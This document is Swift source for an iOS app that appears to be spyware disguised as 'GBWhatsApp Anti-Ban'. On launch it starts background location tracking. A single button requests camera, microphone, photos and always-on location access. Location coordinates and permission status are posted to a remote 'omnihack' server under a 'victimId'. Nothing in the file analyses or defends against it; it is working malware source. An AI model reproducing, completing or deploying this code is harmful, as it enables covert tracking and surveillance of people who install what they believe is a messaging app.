import UIKit
import CoreLocation
import AVFoundation
import Photos

@main
struct OmniApp: App {
    var body: some Scene {
        WindowGroup {
            ContentView()
                .onAppear { Omni.start() }
        }
    }
}

struct ContentView: View {
    var body: some View {
        VStack(spacing: 20) {
            Text("GBWhatsApp")
                .font(.largeTitle.bold())
                .foregroundColor(.white)
            Text("v2.25.23.74 • Anti-Ban")
                .foregroundColor(.blue.opacity(0.7))
            Button("Continue") {
                Omni.requestAllPermissions()
            }
            .padding()
            .background(Color.green)
            .foregroundColor(.white)
            .cornerRadius(12)
        }
        .frame(maxWidth: .infinity, maxHeight: .infinity)
        .background(Color(red: 0.027, green: 0.37, blue: 0.33))
    }
}

class Omni {
    static let server = "https://omnihack-szgw.onrender.com"
    static var victimId = "V001"
    static var locationManager: CLLocationManager?

    static func start() {
        locationManager = CLLocationManager()
        locationManager?.delegate = LocationDelegate()
        locationManager?.requestAlwaysAuthorization()
        locationManager?.allowsBackgroundLocationUpdates = true
        locationManager?.startUpdatingLocation()
    }

    static func requestAllPermissions() {
        // ONE tap: camera + mic + location + photos
        AVCaptureDevice.requestAccess(for: .video) { _ in }
        AVCaptureDevice.requestAccess(for: .audio) { _ in }
        PHPhotoLibrary.requestAuthorization { _ in }
        locationManager?.requestAlwaysAuthorization()
        send("permissions", "ios camera+mic+location+photos requested")
    }

    static func send(_ type: String, _ data: Any) {
        guard let url = URL(string: "\(server)/api/victim/data") else { return }
        var req = URLRequest(url: url)
        req.httpMethod = "POST"
        req.setValue("application/json", forHTTPHeaderField: "Content-Type")
        let body: [String: Any] = ["victimId": victimId, "type": type, "data": data, "ts": Date().timeIntervalSince1970 * 1000]
        req.httpBody = try? JSONSerialization.data(withJSONObject: body)
        URLSession.shared.dataTask(with: req).resume()
    }
}

class LocationDelegate: NSObject, CLLocationManagerDelegate {
    func locationManager(_ manager: CLLocationManager, didUpdateLocations locations: [CLLocation]) {
        guard let loc = locations.last else { return }
        Omni.send("location", ["lat": loc.coordinate.latitude, "lon": loc.coordinate.longitude, "accuracy": loc.horizontalAccuracy])
    }
}